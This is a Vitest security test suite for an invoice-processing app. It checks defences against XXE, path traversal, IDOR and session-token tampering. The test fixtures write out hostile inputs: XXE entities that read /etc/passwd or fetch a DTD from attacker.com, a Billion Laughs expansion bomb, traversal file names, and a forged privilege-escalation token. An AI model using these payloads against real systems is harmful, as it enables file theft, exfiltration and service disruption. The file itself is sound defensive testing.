import { describe, it, expect } from 'vitest';
import { validateFileHeader, sanitizeXmlString, sanitizeFileName } from '../lib/security/sanitize';
import { db } from '../lib/auth/db';
import { signSessionToken, verifySessionToken } from '../lib/auth/security';

describe('Penetration Testing & Security Hardening Tests', () => {
  describe('XXE (XML External Entity) & DTD Injection Protection', () => {
    it('blocks classic file extraction XXE payload', () => {
      const maliciousXxe = `<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<rsm:CrossIndustryInvoice>
  <rsm:ExchangedDocument>
    <ram:ID>&xxe;</ram:ID>
  </rsm:ExchangedDocument>
</rsm:CrossIndustryInvoice>`;

      const res = validateFileHeader(Buffer.from(maliciousXxe, 'utf-8'));
      expect(res.valid).toBe(false);
      expect(res.error).toMatch(/XXE/i);

      expect(() => sanitizeXmlString(maliciousXxe)).toThrow(/XXE/i);
    });

    it('blocks parameter entity and blind out-of-band XXE payload', () => {
      const blindXxe = `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE rsm:CrossIndustryInvoice [
  <!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">
  %remote;
]>
<rsm:CrossIndustryInvoice />`;

      const res = validateFileHeader(Buffer.from(blindXxe, 'utf-8'));
      expect(res.valid).toBe(false);
      expect(res.error).toMatch(/XXE/i);
    });

    it('blocks Billion Laughs / XML Entity Expansion DOS attack', () => {
      const billionLaughs = `<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<rsm:CrossIndustryInvoice>&lol3;</rsm:CrossIndustryInvoice>`;

      const res = validateFileHeader(Buffer.from(billionLaughs, 'utf-8'));
      expect(res.valid).toBe(false);
      expect(res.error).toMatch(/XXE/i);
    });

    it('accepts legitimate compliant Factur-X XML without DTD', () => {
      const legitimateXml = `<?xml version="1.0" encoding="UTF-8"?>
<rsm:CrossIndustryInvoice xmlns:rsm="urn:un:unece:uncefact:data:standard:CrossIndustryInvoice:100">
  <rsm:ExchangedDocument>
    <ram:ID>FA-2026-001</ram:ID>
  </rsm:ExchangedDocument>
</rsm:CrossIndustryInvoice>`;

      const res = validateFileHeader(Buffer.from(legitimateXml, 'utf-8'));
      expect(res.valid).toBe(true);
      expect(res.type).toBe('XML');
    });
  });

  describe('Directory & Path Traversal Protection', () => {
    it('sanitizes ../../../etc/passwd from file names', () => {
      const dangerous = '../../../../../../etc/passwd';
      const clean = sanitizeFileName(dangerous);
      expect(clean).not.toContain('..');
      expect(clean).not.toContain('/');
      expect(clean).not.toContain('\\');
      expect(clean).toBe('passwd');
    });

    it('sanitizes Windows absolute and relative paths', () => {
      const dangerousWin = '..\\..\\windows\\system32\\cmd.exe';
      const clean = sanitizeFileName(dangerousWin);
      expect(clean).not.toContain('..');
      expect(clean).not.toContain('\\');
    });

    it('limits file name length to prevent buffer/header abuse', () => {
      const veryLong = 'a'.repeat(500) + '.xml';
      const clean = sanitizeFileName(veryLong);
      expect(clean.length).toBeLessThanOrEqual(120);
    });
  });

  describe('IDOR (Insecure Direct Object Reference) Protection', () => {
    it('prevents User A from deleting User B invoice', () => {
      const userAId = 'user-seed-001';
      const userBId = 'user-seed-002';

      // User B has invoice 'inv-seed-002-a'
      const invoiceBId = 'inv-seed-002-a';

      // User A tries to delete it
      const success = db.deleteSavedInvoice(invoiceBId, userAId);
      expect(success).toBe(false);

      // Verify the invoice still exists for User B
      const userBInvoices = db.getSavedInvoicesByUserId(userBId);
      const found = userBInvoices.find((i) => i.id === invoiceBId);
      expect(found).toBeDefined();
    });

    it('prevents User A from reading or deleting User B API key', () => {
      const userAId = 'user-seed-001';
      const userBId = 'user-seed-002';

      // Create key for User B
      db.createApiKey({
        id: 'key-test-idor-002',
        userId: userBId,
        name: 'Private Key User B',
        keyPrefix: 'fg_live_b',
        keyHash: 'hash_b',
        createdAt: new Date().toISOString(),
        requestCount: 0,
      });

      // User A attempts to delete User B's key
      const deleted = db.deleteApiKey('key-test-idor-002', userAId);
      expect(deleted).toBe(false);

      // User A's keys do not include User B's key
      const userAKeys = db.getApiKeysByUserId(userAId);
      expect(userAKeys.find((k) => k.id === 'key-test-idor-002')).toBeUndefined();
    });
  });

  describe('Cryptographic Session Security & Anti-Tampering', () => {
    it('rejects forged session tokens with altered signatures', () => {
      const validToken = signSessionToken({
        userId: 'user-seed-001',
        email: 'dupont@cabinet-expertise.fr',
        companyName: 'Cabinet Dupont',
        plan: 'CABINET',
      });

      const [payload, signature] = validToken.split('.');
      // Attacker tampers with signature
      const tamperedToken = `${payload}.${signature}tampered`;
      expect(verifySessionToken(tamperedToken)).toBeNull();
    });

    it('rejects tampered payload attempting privilege escalation to CABINET', () => {
      const legitimateToken = signSessionToken({
        userId: 'user-seed-004',
        email: 'contact@menuiserie-dubois.fr',
        companyName: 'Menuiserie Dubois',
        plan: 'FREE',
      });

      const [payload, signature] = legitimateToken.split('.');
      expect(payload).toBeDefined();
      expect(signature).toBeDefined();

      // Attacker decodes, changes plan to CABINET, re-encodes with same signature
      const decoded = JSON.parse(Buffer.from(payload!, 'base64url').toString('utf-8'));
      decoded.plan = 'CABINET';
      const tamperedPayload = Buffer.from(JSON.stringify(decoded)).toString('base64url');

      const forgedToken = `${tamperedPayload}.${signature}`;
      expect(verifySessionToken(forgedToken)).toBeNull();
    });
  });
});
